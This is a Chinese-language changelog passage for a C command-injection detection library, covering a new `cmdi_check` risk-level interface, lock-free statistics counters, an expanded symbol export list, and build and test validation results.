- **极简接口**：`cmdi_check(input, len)` 单函数返回 0..4 风险等级（`CMDI_LVL_*`），集成方首选入口；`cmdi_eval` 保留为需要 reason/syntax 位图的完整诊断路径。
- **可观测性**：`cmdi_stats_t { evals, levels[5], obfuscated }` 无锁 relaxed 原子计数（无锁、无 malloc、任意线程并发快照/重置）；`cmdi_stats()` 快照、`cmdi_stats_reset()` 清零；CLI 批量/基准/fuzz 结束与 demo/quickstart 输出统计。
- **导出符号**：5 → 8（新增 `cmdi_check`/`cmdi_stats`/`cmdi_stats_reset`，增量兼容）；`make exports` 门禁同步为 8。
- **验证**：`make all` 零警告；hard benign 批量输出 `evals=90 levels[NONE=77 LOW=13 ...]`；demo 640 evals 分档计数正确；quickstart 以 `cmdi_check` 集成；`make test`/`make eval`/`make gate` 通过。
